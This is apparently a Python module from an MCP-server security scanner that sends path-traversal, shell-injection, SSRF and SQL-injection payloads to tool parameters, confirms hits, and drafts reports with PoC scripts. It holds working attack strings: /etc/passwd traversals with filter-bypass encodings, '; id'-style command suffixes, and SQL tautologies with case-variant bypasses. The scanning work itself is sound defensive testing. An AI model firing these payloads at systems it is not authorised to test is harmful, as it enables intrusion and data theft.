"""Active probing: send attack arguments to MCP tools and confirm a real effect.

The static/description audit (`mcp_core`) reads what a server shows the model. This module
tests the server's *code*: it sends path-traversal, OS-command-injection and SSRF payloads
to each string parameter and confirms exploitation only by an effect the payload itself
cannot fake -- content from outside the intended scope (`/etc/passwd`), the output of a
command the server was never asked to run (`id`), or a request arriving at a listener we
control. No proof, no finding, so false positives are near-impossible.

This is intrusive and MUST be opt-in: it is never run by the normal audit. It runs one
parameter at a time, other required parameters filled with benign values, against a target
you are authorised to test -- in practice a sandbox, against planted sentinels.

    findings = await probe_tools(client, tools)   # each: kind, tool, param, payload, proof
"""

from __future__ import annotations

import asyncio
import contextvars
import os
import re
import secrets
import threading
from collections.abc import Awaitable, Callable, Iterator
from contextlib import contextmanager
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import TYPE_CHECKING, Any
from urllib.parse import quote

from strix.tools.mcp_client import mcp_core


if TYPE_CHECKING:
    from strix.tools.mcp_client.mcp_core import Approve


# Set for the duration of one probe_tools() call; read by _call_result. A ContextVar
# (not a parameter threaded through all 18 internal call sites) so gating an exploit
# payload before it runs needs one change here and in probe_tools, not at every call site.
_approve_var: contextvars.ContextVar[Approve | None] = contextvars.ContextVar(
    "_approve_var", default=None
)


# Proof patterns: text that can only appear if the attack actually executed, never because
# the server echoed our payload back (the payloads below contain none of these strings).
_PASSWD = re.compile(r"root:[^\n:]*:0:[0-9]+:")  # a /etc/passwd line: arbitrary file read
_ID = re.compile(r"uid=\d+\([^)]*\)\s*gid=\d+")  # output of `id(1)`: command execution

# One benign base value per payload family, so the call is valid before we taint one argument.
_TRAVERSAL = [
    "../../../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",  # some servers URL-decode first
    "/etc/passwd",
]
# Tier 2: alternate encodings that bypass a naive string-blacklist filter rather than a real
# containment check -- tried ONLY when every tier-1 payload for this param came back blocked
# (error or a rejection phrase), never as a blanket retry. Adapted from ARTEX's "planner re-plans
# when blocked" idea, kept deterministic (no LLM in the loop, just a second rung on the ladder).
_TRAVERSAL_TIER2 = [
    "..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",  # double URL-encoded
    "..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",  # overlong UTF-8 '/'
    "....//....//....//....//....//....//....//etc/passwd",  # survives a naive one-pass "../" strip
    "..\\..\\..\\..\\..\\..\\..\\etc\\passwd",  # backslash separator
]
# `id` proves execution; the arithmetic marker is a fallback where `id` is absent. The
# expected product is checked by the caller, not sent, so its presence proves evaluation.
_CMD_SUFFIXES = ["; id", "| id", "$(id)", "`id`", "& id", "\nid"]


def _cmd_payloads(base: str) -> list[str]:
    return [base + s for s in _CMD_SUFFIXES]


# SQL injection via a boolean differential. A vulnerable tool concatenates an identifier/value
# argument straight into a query, so a tautology-TRUE payload dumps rows that a specific id never
# would, while the tautology-FALSE twin returns nothing. A parameterised-safe tool, and a tool
# that merely searches for the literal string, leave BOTH empty -- which is what keeps "run this
# SQL" tools (where injecting SQL is the intended function, not a flaw) and plain search off this.
def _sqli_pairs(base: str) -> list[tuple[str, str]]:
    """(_true, _false) payload twins across quote styles; same `base` so only the tautology differs."""
    return [
        (f"{base}' OR '1'='1", f"{base}' OR '1'='2"),
        (f"{base}' OR '1'='1' -- ", f"{base}' OR '1'='2' -- "),
        (f'{base}" OR "1"="1', f'{base}" OR "1"="2'),
        (f"{base} OR 1=1", f"{base} OR 1=2"),  # unquoted / numeric context
    ]


def _sqli_pairs_tier2(base: str) -> list[tuple[str, str]]:
    """Tier 2: case-variant bypasses for a literal, case-sensitive blacklist on "OR" (a common
    naive filter), tried only when every tier-1 pair was blocked. SQL keywords are
    case-insensitive to the engine but not to a substring check, so "oR"/"Or" slip through a
    check for the exact string "OR" while still parsing as the keyword. Verified against
    SQLite directly -- a comment-split form ("O/**/R") was tried and dropped: SQLite's
    tokenizer does not re-join a keyword split by a comment (that trick is MySQL-specific), so
    it would have been a payload that looks clever but does not actually work."""
    return [
        (f"{base}' oR '1'='1", f"{base}' oR '1'='2"),
        (f"{base}' Or '1'='1", f"{base}' Or '1'='2"),
        (f"{base}' or '1'='1' -- ", f"{base}' or '1'='2' -- "),
    ]


def _looks_stringy(schema: dict[str, Any]) -> bool:
    t = schema.get("type")
    return t == "string" or (isinstance(t, list) and "string" in t) or t is None


def _base_args(tool: mcp_core.ToolDef, param: str, value: str | list[str]) -> dict[str, Any]:
    """Benign values for every required parameter, with `param` replaced by `value`
    (a list for the array-of-strings injection point: see `_injection_points`)."""
    args = mcp_core.sample_arguments(tool.input_schema)
    args[param] = value
    return args


def _injection_points(tool: mcp_core.ToolDef) -> list[tuple[str, Callable[[str], dict[str, Any]]]]:
    """Every place in a tool's arguments where a string payload can be injected: each
    string parameter, and each array-of-strings parameter (payload as a one-element list --
    argv arrays are where command/query servers actually take attacker input). Returns
    (label, place) pairs; place(payload) builds the full argument dict."""

    def _string_place(p: str) -> Callable[[str], dict[str, Any]]:
        return lambda payload: _base_args(tool, p, payload)

    def _array_place(p: str) -> Callable[[str], dict[str, Any]]:
        return lambda payload: _base_args(tool, p, [payload])

    points: list[tuple[str, Callable[[str], dict[str, Any]]]] = []
    props = (tool.input_schema or {}).get("properties", {}) or {}
    for param, schema in props.items():
        if not isinstance(schema, dict):
            continue
        if _looks_stringy(schema):
            points.append((param, _string_place(param)))
        elif (
            schema.get("type") == "array"
            and isinstance(schema.get("items"), dict)
            and _looks_stringy(schema["items"])
        ):
            points.append((f"{param}[]", _array_place(param)))
    return points


@contextmanager
def _ssrf_listener() -> Iterator[tuple[str, set[str]]]:
    """A loopback HTTP server that records the nonces it is asked for. Yields a URL template
    containing `{nonce}` and the live set of nonces seen, so the caller fires then checks."""
    seen: set[str] = set()

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            seen.add(self.path.lstrip("/"))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *a: Any) -> None:  # silence
            return

    httpd = HTTPServer(("127.0.0.1", 0), Handler)
    port = httpd.server_address[1]
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    try:
        # host.docker.internal lets a sandboxed server reach the host; harmless on loopback.
        yield f"http://{{host}}:{port}/{{nonce}}", seen
    finally:
        httpd.shutdown()
        httpd.server_close()


async def _call_result(
    client: Any, tool: str, args: dict[str, Any], timeout: float
) -> tuple[str, bool]:
    """Returns (text, is_error). A crash or validation error counts as an error with no text.
    Refused by an approval gate also counts as an error -- the payload never ran, so it
    cannot have produced a proof."""
    approve = _approve_var.get()
    if approve is not None:
        blocked = await approve(tool, args)
        if blocked is not None:
            return "", True
    try:
        async with mcp_core._session(client) as c:
            result = await asyncio.wait_for(c.call_tool(tool, args), timeout)
    except Exception:  # noqa: BLE001 - a crash/validation error is not a confirmed finding
        return "", True
    text = "\n".join(b.text for b in (result.content or []) if getattr(b, "text", None))
    return text, bool(getattr(result, "isError", False) or getattr(result, "is_error", False))


async def _call_text(client: Any, tool: str, args: dict[str, Any], timeout: float) -> str:
    text, _ = await _call_result(client, tool, args, timeout)
    return text


async def probe_tools(
    client: Any,
    tools: list[mcp_core.ToolDef],
    *,
    timeout: float = 10.0,
    ssrf_hosts: tuple[str, ...] = ("127.0.0.1", "localhost"),
    on_attempt: Callable[[dict[str, Any]], Awaitable[None]] | None = None,
    approve: Approve | None = None,
) -> list[dict[str, Any]]:
    """Probe every string parameter of every tool. Returns one finding per confirmed
    exploit (kind, tool, param, payload, proof). Unconfirmed attempts yield nothing.

    `approve`, if given, is awaited before every payload is sent (see `mcp_core.invoke_tool`);
    a refused call is treated the same as a crash -- no proof, no finding."""
    findings: list[dict[str, Any]] = []
    _approve_token = _approve_var.set(approve)

    with _ssrf_listener() as (url_tmpl, seen):
        for tool in tools:
            for param, place in _injection_points(tool):
                # --- path traversal: proof is /etc/passwd content ---
                # Tier 1 first; if EVERY tier-1 payload was blocked (error or a rejection phrase --
                # not just "processed, no effect"), escalate to tier-2 bypass encodings before
                # moving on. Adapted from ARTEX's "re-plan when blocked" idea: a bounded, two-rung
                # ladder, not an open-ended retry loop.
                found_trav = False
                blocked_all = True
                for payload in _TRAVERSAL:
                    args = place(payload)
                    text, err = await _call_result(client, tool.name, args, timeout)
                    m = _PASSWD.search(text)
                    if m:
                        findings.append(
                            dict(
                                kind="path_traversal",
                                tool=tool.name,
                                param=param,
                                payload=payload,
                                proof=m.group(0),
                                arguments=args,
                            )
                        )
                        found_trav = True
                        break
                    if not _looks_blocked(text, err):
                        blocked_all = False
                if not found_trav and blocked_all:
                    for payload in _TRAVERSAL_TIER2:
                        args = place(payload)
                        m = _PASSWD.search(await _call_text(client, tool.name, args, timeout))
                        if m:
                            findings.append(
                                dict(
                                    kind="path_traversal",
                                    tool=tool.name,
                                    param=param,
                                    payload=payload,
                                    proof=m.group(0),
                                    arguments=args,
                                    tier2=True,
                                )
                            )
                            break

                # --- command injection: proof is `id` output (or an arithmetic marker) ---
                # No tier-2 ladder here: once a filter truly blocks every POSIX shell separator
                # (;|&`$(\n -- tier-1's own set), there is no other generic way to sequence a
                # second command, so a claimed "bypass" beyond that would not actually be one.
                marker = secrets.randbelow(9000) + 1000
                expected = str(marker * marker)
                arith = f"$(( {marker} * {marker} ))"
                base = os.getenv(
                    "STRIX_PROBE_CMD_BASE", "x"
                )  # a whitelisted cmd, for restricted shells
                for payload in _cmd_payloads(base) + [f"{base}; echo {arith}"]:
                    args = place(payload)
                    out = await _call_text(client, tool.name, args, timeout)
                    m = _ID.search(out)
                    proof = (
                        m.group(0)
                        if m
                        else (expected if expected in out and arith not in out else None)
                    )
                    if proof:
                        findings.append(
                            dict(
                                kind="command_injection",
                                tool=tool.name,
                                param=param,
                                payload=payload,
                                proof=proof,
                                arguments=args,
                            )
                        )
                        break

                # --- SSRF: proof is our listener being hit with the nonce we sent ---
                for host in ssrf_hosts:
                    nonce = secrets.token_hex(8)
                    payload = url_tmpl.format(host=host, nonce=nonce)
                    args = place(payload)
                    await _call_text(client, tool.name, args, timeout)
                    await asyncio.sleep(0.05)  # let the listener thread record the request
                    if nonce in seen:
                        findings.append(
                            dict(
                                kind="ssrf",
                                tool=tool.name,
                                param=param,
                                payload=payload,
                                proof="listener received the request",
                                arguments=args,
                            )
                        )
                        break

                # --- SQL injection: proof is a tautology-TRUE dumping data its FALSE twin does not ---
                sqli_base = f"zzz{secrets.token_hex(6)}"  # an id that cannot match a real row
                found_sqli = False
                blocked_all_sqli = True
                for p_true, p_false in _sqli_pairs(sqli_base):
                    r_true, e_true = await _call_result(client, tool.name, place(p_true), timeout)
                    r_false, e_false = await _call_result(
                        client, tool.name, place(p_false), timeout
                    )
                    n_true = _norm_response(r_true, p_true, p_false, sentinel=sqli_base)
                    n_false = _norm_response(r_false, p_true, p_false, sentinel=sqli_base)
                    # "Blocked" here means the TRUE payload itself was rejected/errored -- e.g. a
                    # WAF-style input filter -- not merely "no matching row", which is the ordinary,
                    # non-vulnerable outcome and must NOT trigger the tier-2 escalation.
                    if not _looks_blocked(n_true, e_true):
                        blocked_all_sqli = False
                    if e_true or e_false:
                        continue
                    false_empty = (not n_false) or bool(_REJECTION.search(n_false))
                    true_data = bool(n_true) and not _REJECTION.search(n_true)
                    if true_data and false_empty and n_true != n_false:
                        findings.append(
                            dict(
                                kind="sql_injection",
                                tool=tool.name,
                                param=param,
                                payload=p_true,
                                payload_false=p_false,
                                proof=f"tautology-TRUE returned data a FALSE twin did not: {n_true[:120]!r}",
                                arguments=place(p_true),
                            )
                        )
                        found_sqli = True
                        break
                if not found_sqli and blocked_all_sqli:
                    for p_true, p_false in _sqli_pairs_tier2(sqli_base):
                        r_true, e_true = await _call_result(
                            client, tool.name, place(p_true), timeout
                        )
                        r_false, e_false = await _call_result(
                            client, tool.name, place(p_false), timeout
                        )
                        if e_true or e_false:
                            continue
                        n_true = _norm_response(r_true, p_true, p_false, sentinel=sqli_base)
                        n_false = _norm_response(r_false, p_true, p_false, sentinel=sqli_base)
                        false_empty = (not n_false) or bool(_REJECTION.search(n_false))
                        true_data = bool(n_true) and not _REJECTION.search(n_true)
                        if true_data and false_empty and n_true != n_false:
                            findings.append(
                                dict(
                                    kind="sql_injection",
                                    tool=tool.name,
                                    param=param,
                                    payload=p_true,
                                    payload_false=p_false,
                                    tier2=True,
                                    proof=f"tautology-TRUE returned data a FALSE twin did not (tier-2 bypass): {n_true[:120]!r}",
                                    arguments=place(p_true),
                                )
                            )
                            break

                if on_attempt:
                    await on_attempt({"tool": tool.name, "param": param})

    # one finding per (kind, tool): the first confirmed payload is enough
    best: dict[tuple[str, str], dict[str, Any]] = {}
    for f in findings:
        best.setdefault((f["kind"], f["tool"]), f)
    _approve_var.reset(_approve_token)
    return list(best.values())


# --------------------------------------------------------------------------- #
# Differential weak signal: path traversal in a tool's OUTBOUND URL construction.
# --------------------------------------------------------------------------- #
# The confirmed-exploit probe above only fires on an un-fakeable effect (file content,
# `id` output, our own listener hit). A traversal that lives in URL *building* -- the
# OpenAPI / REST-proxy pattern, e.g. FastMCP CVE-2026-32871 -- escapes an intended URL
# prefix to reach an unexposed endpoint on the server's OWN upstream. That effect is only
# observable if you control that upstream, which a black-box audit does not, so it is never
# auto-confirmed. Instead we raise a WEAK signal (a manual-review lead): send a raw `../`
# value and a dot-free control of equal depth and the same sentinel. A tool that embeds the
# value literally treats them alike (identical response once the echoed input is normalised
# out); a tool that RESOLVES `../` during URL building sends them to different endpoints, so
# the responses diverge. Divergence on that exact pair -> a lead, not a finding.
_DIFF_DEPTH = 6
# A response that reads as a rejection is containment, not a reached endpoint -- a correct path
# validator returns a *different* refusal for an out-of-root value than for an in-root miss, and
# that difference must not be mistaken for a traversal reaching a new endpoint.
_REJECTION = re.compile(
    r"\b(error|not allowed|not permitted|outside|denied|forbidden|invalid|illegal|"
    r"refus\w*|unable|cannot|can't|no such|not found|does not exist|bad request)\b",
    re.I,
)


def _looks_blocked(text: str, is_error: bool) -> bool:
    """True if a response signals the input was rejected/filtered by some check, as opposed to
    processed normally with no effect. Used to decide whether a tier-1 payload family was met
    with a filter (worth trying a tier-2 bypass encoding) or just isn't exploitable here (not
    worth escalating -- escalating on every non-finding would double runtime for no reason and
    risk new false positives on tools that simply process the input safely)."""
    return is_error or bool(_REJECTION.search(text or ""))


# ISO-8601 timestamps change on every call regardless of the argument (an "at"/"createdAt" field
# a response includes for its own bookkeeping) and so must not be read as the argument changing
# the response: found via a real false positive -- pendpost's radar_mark_copy_posted differed
# from its own control ONLY in an "at" timestamp's millisecond digit, nothing else.
_TIMESTAMP = re.compile(r"\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})?")


def _norm_response(text: str, *echoed: str, sentinel: str) -> str:
    """Strip our own payload text (raw and URL-encoded), the sentinel, and any timestamp from a
    response, so what remains is the server's *semantic* answer to the argument, not an echo of
    what we sent or a per-call bookkeeping field that varies regardless of the argument."""
    s = text or ""
    for p in echoed:
        if not p:
            continue
        for form in (p, quote(p, safe=""), quote(p)):
            s = s.replace(form, "")
    s = s.replace(sentinel, "")
    s = _TIMESTAMP.sub("", s)
    return re.sub(r"\s+", " ", s).strip()


async def differential_traversal_signals(
    client: Any,
    tools: list[mcp_core.ToolDef],
    *,
    timeout: float = 10.0,
    on_attempt: Callable[[dict[str, Any]], Awaitable[None]] | None = None,
    approve: Approve | None = None,
) -> list[dict[str, Any]]:
    """Weak (manual-review) signals for URL-construction path traversal. Never a confirmation.
    One signal per (tool, param) whose `../` vs dot-free-control responses diverge.

    `approve`, if given, gates every payload the same way `probe_tools` does -- this phase
    sends its own `../` payloads and must not run them once `audit_server`'s sweep has
    already been refused for a tool."""
    signals: list[dict[str, Any]] = []
    _approve_token = _approve_var.set(approve)
    segs = "/".join(f"seg{i}" for i in range(_DIFF_DEPTH))
    for tool in tools:
        for param, place in _injection_points(tool):
            s_t, s_a, s_b = (secrets.token_hex(6) for _ in range(3))
            trav = "../" * _DIFF_DEPTH + s_t  # resolves away the prefix in a vulnerable urljoin
            ctrl_a = f"{segs}/{s_a}"  # two dot-free controls of equal depth, distinct values
            ctrl_b = f"{segs}/{s_b}"
            (r_t, err_t) = await _call_result(client, tool.name, place(trav), timeout)
            (r_a, err_a) = await _call_result(client, tool.name, place(ctrl_a), timeout)
            (r_b, err_b) = await _call_result(client, tool.name, place(ctrl_b), timeout)
            if on_attempt:
                await on_attempt({"tool": tool.name, "param": param})
            n_t = _norm_response(r_t, trav, ctrl_a, ctrl_b, sentinel=s_t)
            n_a = _norm_response(r_a, trav, ctrl_a, ctrl_b, sentinel=s_a)
            n_b = _norm_response(r_b, trav, ctrl_a, ctrl_b, sentinel=s_b)
            # Fire only when ALL of:
            #  - every call succeeded (non-error) and the traversal returned real, non-rejection
            #    content (a correct validator refuses the traversal with an error/rejection string);
            #  - the two in-bounds controls AGREE once the echo is normalised out -- if they differ,
            #    the tool is stateful/nondeterministic (counters, timestamps) and the differential
            #    cannot be trusted;
            #  - the traversal response then differs from that stable control baseline, i.e. `../`
            #    reached somewhere the dot-free value did not. That is the OpenAPI/REST-proxy escape
            #    (e.g. FastMCP CVE-2026-32871). It is a LEAD, never an auto-confirmation: reaching an
            #    unexposed endpoint on the server's own upstream has no un-fakeable black-box proof.
            if (
                not (err_t or err_a or err_b)
                and n_t
                and not _REJECTION.search(n_t)
                and n_a == n_b
                and n_t != n_a
            ):
                signals.append(
                    {
                        "kind": "url_path_traversal_suspected",
                        "subject": tool.name,
                        "param": param,
                        "severity": "medium",
                        "evidence": [
                            f"`{param}`: a `../`-traversal value reached different content than two "
                            "dot-free controls of equal depth that agreed with each other -- consistent "
                            "with `../` being resolved during outbound URL construction (the OpenAPI/"
                            "REST-proxy pattern; escaping an intended URL prefix). NOT confirmed: "
                            "reaching an unexposed endpoint on the server's own upstream has no "
                            "un-fakeable black-box proof. Manual review: check whether the traversal "
                            "value reaches an endpoint the tool was not meant to call.",
                            f"traversal response (normalised): {n_t[:160]!r}",
                            f"control response (normalised): {n_a[:160]!r}",
                        ],
                    }
                )
    _approve_var.reset(_approve_token)
    return signals


# --------------------------------------------------------------------------- #
# Cross-tool chaining: does a leaked URL from one confirmed finding unlock a
# DIFFERENT tool? Adapted from the "lateral movement" stage of a human pentest.
# Deliberately narrow: only a URL is ever harvested and replayed, never a
# password/token/API-key/credential-shaped value -- feeding a found secret into
# another tool to see if it is ACCEPTED is verifying that secret, which this
# project never does, in a lab or against anyone else's server. A URL is a
# location, not a credential, so trying it elsewhere carries no such risk.
# Like the URL-traversal signal above, this is a WEAK (manual-review) lead,
# never a confirmed finding: a second tool's response changing is not generic
# black-box proof that access was actually escalated, only that the leaked
# value mattered to it, which is suspicious but needs a human to interpret.
# --------------------------------------------------------------------------- #
_LEAKED_URL = re.compile(r"https?://[^\s\"'<>]+")
# A value this close to a credential keyword is skipped, even if shaped like a URL
# (e.g. a connection string with embedded creds) -- never chained anywhere.
_CREDENTIAL_NEARBY = re.compile(
    r"\b(api[_-]?key|secret|password|passwd|token|bearer|private[_-]?key|credential)\b", re.I
)
# Tools' parameters that look like they take a URL/host/location, vs. ones that take a
# credential -- a chained artifact is only ever tried in the former, never the latter.
_REF_PARAM = re.compile(r"(url|uri|link|host|endpoint|target|address)", re.I)
_AUTHY_PARAM = re.compile(r"(password|token|secret|api[_-]?key|bearer|credential|auth)", re.I)


def _harvest_urls(text: str) -> list[str]:
    """Pull URLs out of leaked text, skipping any sitting near a credential keyword
    (e.g. a connection string) so nothing credential-shaped is ever harvested."""
    out: list[str] = []
    for m in _LEAKED_URL.finditer(text or ""):
        val = m.group(0).rstrip(".,;:)\"'")
        window = (text or "")[max(0, m.start() - 40) : m.end() + 10]
        if _CREDENTIAL_NEARBY.search(window):
            continue
        if val not in out:
            out.append(val)
    return out


def _url_twin(value: str) -> str:
    """A same-shape URL that is a different, unrelated location."""
    return re.sub(r"://[^/]+", f"://198.51.100.{secrets.randbelow(254) + 1}", value, count=1)


async def chain_findings(
    client: Any,
    tools: list[mcp_core.ToolDef],
    findings: list[dict[str, Any]],
    *,
    timeout: float = 10.0,
    on_attempt: Callable[[dict[str, Any]], Awaitable[None]] | None = None,
    approve: Approve | None = None,
) -> list[dict[str, Any]]:
    """For each confirmed finding that leaked real text, pull out any URL it contains
    (never a credential-shaped value) and try it against OTHER tools' URL/host-shaped
    parameters (never an auth-shaped one), to see whether that exact URL unlocks a
    different response than two independently-wrong control URLs that agree with each
    other -- the same two-control-agreement standard as the traversal signal above.
    Always a weak signal, never auto-confirmed.

    `approve`, if given, gates every call this phase makes, including the replay of an
    already-confirmed finding used to re-extract its leaked text."""
    signals: list[dict[str, Any]] = []
    _approve_token = _approve_var.set(approve)
    for f in findings:
        if f["kind"] not in ("path_traversal", "command_injection", "sql_injection"):
            continue
        leaked = await _call_text(client, f["tool"], f["arguments"], timeout)
        urls = _harvest_urls(leaked)
        if not urls:
            continue
        for tool in tools:
            if tool.name == f["tool"]:
                continue
            for param, place in _injection_points(tool):
                if _AUTHY_PARAM.search(param) or not _REF_PARAM.search(param):
                    continue
                for url in urls[:3]:  # cap: don't hammer every tool with every leaked URL
                    ctrl_a, ctrl_b = _url_twin(url), _url_twin(url)
                    r_val, e_val = await _call_result(client, tool.name, place(url), timeout)
                    r_a, e_a = await _call_result(client, tool.name, place(ctrl_a), timeout)
                    r_b, e_b = await _call_result(client, tool.name, place(ctrl_b), timeout)
                    if on_attempt:
                        await on_attempt({"tool": tool.name, "param": param})
                    n_val = _norm_response(r_val, url, ctrl_a, ctrl_b, sentinel=url)
                    n_a = _norm_response(r_a, url, ctrl_a, ctrl_b, sentinel=ctrl_a)
                    n_b = _norm_response(r_b, url, ctrl_a, ctrl_b, sentinel=ctrl_b)
                    twins_agree = (n_a == n_b) and (e_a == e_b)
                    if twins_agree and not e_val and n_val != n_a:
                        signals.append(
                            {
                                "kind": "cross_tool_chaining_suspected",
                                "subject": tool.name,
                                "param": param,
                                "severity": "medium",
                                "evidence": [
                                    f"`{param}` on `{tool.name}`: a URL leaked via the confirmed "
                                    f"{f['kind']} on `{f['tool']}.{f['param']}` produced a different "
                                    "response than two independently-wrong control URLs that agreed "
                                    "with each other. NOT confirmed: a changed response is not generic "
                                    "black-box proof of escalated access. Manual review: check whether "
                                    f"`{tool.name}` actually reaches privileged data at this address.",
                                    f"leaked URL tried: {url!r}",
                                    f"response to leaked URL (normalised): {n_val[:160]!r}",
                                    f"response to control URLs (normalised, both agreed): {n_a[:160]!r}",
                                ],
                            }
                        )
                        break
    _approve_var.reset(_approve_token)
    return signals


# --------------------------------------------------------------------------- #
# Reports: one draft per confirmed exploit, with a PoC that replays it.
# --------------------------------------------------------------------------- #
# CVSS 3.1 vectors. These are direct code-level exploits reached over the wire with no
# agent in the loop (UI:N), unlike the poisoning findings which need an agent (UI:R).
_CVSS = {
    "command_injection": dict(
        attack_vector="N",
        attack_complexity="L",
        privileges_required="N",
        user_interaction="N",
        scope="C",
        confidentiality="H",
        integrity="H",
        availability="H",
    ),
    "path_traversal": dict(
        attack_vector="N",
        attack_complexity="L",
        privileges_required="N",
        user_interaction="N",
        scope="U",
        confidentiality="H",
        integrity="N",
        availability="N",
    ),
    "ssrf": dict(
        attack_vector="N",
        attack_complexity="L",
        privileges_required="N",
        user_interaction="N",
        scope="C",
        confidentiality="H",
        integrity="L",
        availability="N",
    ),
    "sql_injection": dict(
        attack_vector="N",
        attack_complexity="L",
        privileges_required="N",
        user_interaction="N",
        scope="U",
        confidentiality="H",
        integrity="H",
        availability="L",
    ),
}
_SEVERITY = {
    "command_injection": "critical",
    "path_traversal": "high",
    "ssrf": "high",
    "sql_injection": "critical",
}

_TEXT = {
    "command_injection": dict(
        title="OS command injection in `{tool}` (`{param}`)",
        description=(
            "Tool `{tool}` passes its `{param}` argument into a shell command without "
            "sanitising it, so argument text is executed as shell. Confirmed by running "
            "`id` through the tool. (OWASP A03; CWE-78)"
        ),
        impact=(
            "Anyone who can call this tool runs arbitrary commands on the server host with the "
            "server's privileges: read or destroy data, pivot, install a backdoor. An AI agent "
            "connected to this server can be steered into it by poisoned input."
        ),
        remediation=(
            "1. Never build shell strings from arguments. Use an argument list with "
            "`shell=False`, or a library call instead of a subprocess.\n"
            "2. Validate the argument against a strict allowlist.\n3. Rotate any secrets "
            "reachable from the host; assume compromise."
        ),
    ),
    "path_traversal": dict(
        title="Path traversal / arbitrary file read in `{tool}` (`{param}`)",
        description=(
            "Tool `{tool}` builds a filesystem path from its `{param}` argument without "
            "containing it to the intended directory, so `../` sequences (or an absolute "
            "path) read files outside it. Confirmed by reading `/etc/passwd`. "
            "(OWASP A01; CWE-22)"
        ),
        impact=(
            "Anyone who can call this tool reads arbitrary files the server can access: source, "
            "configuration, credentials, keys. An AI agent can be steered into disclosing them."
        ),
        remediation=(
            "1. Resolve the final path and verify it stays within the intended root "
            "(`realpath` + prefix check) before opening it.\n2. Reject `..`, absolute paths "
            "and symlinks that escape the root.\n3. Serve by id from an allowlist, not by raw path."
        ),
    ),
    "sql_injection": dict(
        title="SQL injection in `{tool}` (`{param}`)",
        description=(
            "Tool `{tool}` concatenates its `{param}` argument into a SQL query instead of "
            "binding it as a parameter, so argument text alters the query. Confirmed by a "
            "boolean differential: a tautology-TRUE value returned rows that its otherwise "
            "identical tautology-FALSE twin did not. (OWASP A03; CWE-89)"
        ),
        impact=(
            "Anyone who can call this tool reads, alters or destroys arbitrary rows in the "
            "database -- not just the rows the tool was meant to expose -- and may escalate to "
            "file or command access depending on the engine. An AI agent can be steered into it."
        ),
        remediation=(
            "1. Use parameterised queries / bound placeholders; never build SQL by string "
            "concatenation.\n2. If an identifier (table/column) must be dynamic, map it "
            "through a strict allowlist.\n3. Apply least-privilege DB credentials."
        ),
    ),
    "ssrf": dict(
        title="Server-side request forgery in `{tool}` (`{param}`)",
        description=(
            "Tool `{tool}` fetches the URL in its `{param}` argument with no restriction on "
            "the destination, so it can be aimed at internal or loopback addresses. "
            "Confirmed: a request reached a listener under the tester's control. "
            "(OWASP A10; CWE-918)"
        ),
        impact=(
            "Anyone who can call this tool makes the server issue requests to internal services "
            "and cloud metadata endpoints (e.g. 169.254.169.254) it should not reach, which can "
            "expose credentials and internal data. An AI agent can be steered into it."
        ),
        remediation=(
            "1. Restrict fetches to an allowlist of hosts/schemes.\n2. Resolve the host and "
            "block private, loopback and link-local ranges (re-check after redirects).\n"
            "3. Disable following redirects, or re-validate each hop."
        ),
    ),
}


def _poc_script(target: Any, finding: dict[str, Any]) -> str:
    kind, tool, args = finding["kind"], finding["tool"], finding.get("arguments") or {}
    head = (
        f"# Reproduces a confirmed {kind} against the live MCP server.\n"
        f'# Requires: pip install "mcp>=1.19,<2". AUTHORIZED TESTING ONLY -- runs an exploit.\n'
        f"import asyncio\n\nimport mcp\n{mcp_core.CONNECT_HELPER}\n"
        f"TARGET = {mcp_core._target_literal(target)}\n"
        f"ARGS = {args!r}\n\n\nasync def main() -> None:\n"
    )
    if kind == "ssrf":
        return head + (
            "    import re, threading\n"
            "    from http.server import BaseHTTPRequestHandler, HTTPServer\n"
            "    seen = []\n"
            "    class H(BaseHTTPRequestHandler):\n"
            "        def do_GET(self):\n"
            "            seen.append(self.path); self.send_response(200); self.end_headers()\n"
            "        def log_message(self, *a): pass\n"
            '    httpd = HTTPServer(("127.0.0.1", 0), H); port = httpd.server_address[1]\n'
            "    threading.Thread(target=httpd.serve_forever, daemon=True).start()\n"
            '    nonce = "poc-ssrf-proof"; url = f"http://127.0.0.1:{port}/{nonce}"\n'
            f"    old = {finding['payload']!r}\n"
            "    def swap(v):  # replace the recorded probe URL wherever it sits (string or list item)\n"
            "        if isinstance(v, str): return url if v == old else v\n"
            "        if isinstance(v, list): return [swap(x) for x in v]\n"
            "        return v\n"
            "    args = {k: swap(v) for k, v in ARGS.items()}\n"
            "    async with _connect(TARGET) as client:\n"
            f"        await client.call_tool({tool!r}, args)\n"
            "    import time; time.sleep(0.2); httpd.shutdown()\n"
            '    assert any(nonce in p for p in seen), "NOT reproduced: no request reached the listener"\n'
            f'    print("REPRODUCED: SSRF in {tool} -- server fetched our internal URL")\n\n\n'
            "asyncio.run(main())\n"
        )
    if kind == "sql_injection":
        return head + (
            f"    true_p = {finding['payload']!r}; false_p = {finding['payload_false']!r}\n"
            "    def swap(v, a, b):  # recorded TRUE payload -> the FALSE twin, wherever it sits\n"
            "        if isinstance(v, str): return b if v == a else v\n"
            "        if isinstance(v, list): return [swap(x, a, b) for x in v]\n"
            "        return v\n"
            "    false_args = {k: swap(v, true_p, false_p) for k, v in ARGS.items()}\n"
            '    def text(r): return "\\n".join(b.text for b in r.content if getattr(b, "text", None))\n'
            "    async with _connect(TARGET) as client:\n"
            f"        t = text(await client.call_tool({tool!r}, ARGS))\n"
            f"        fr = text(await client.call_tool({tool!r}, false_args))\n"
            '    assert t.strip() and t != fr, f"NOT reproduced: TRUE/FALSE did not diverge ({t[:120]!r} vs {fr[:120]!r})"\n'
            f'    print("REPRODUCED: SQL injection in {tool} -- tautology-TRUE dumped data its FALSE twin did not")\n\n\n'
            "asyncio.run(main())\n"
        )
    proof = finding["proof"]
    check = (
        're.search(r"root:[^\\n:]*:0:[0-9]+:", observed)'
        if kind == "path_traversal"
        else 're.search(r"uid=\\d+\\([^)]*\\)\\s*gid=\\d+", observed)'
    )
    what = (
        "arbitrary file read (/etc/passwd)"
        if kind == "path_traversal"
        else "command execution (`id`)"
    )
    return head + (
        "    import re\n"
        "    async with _connect(TARGET) as client:\n"
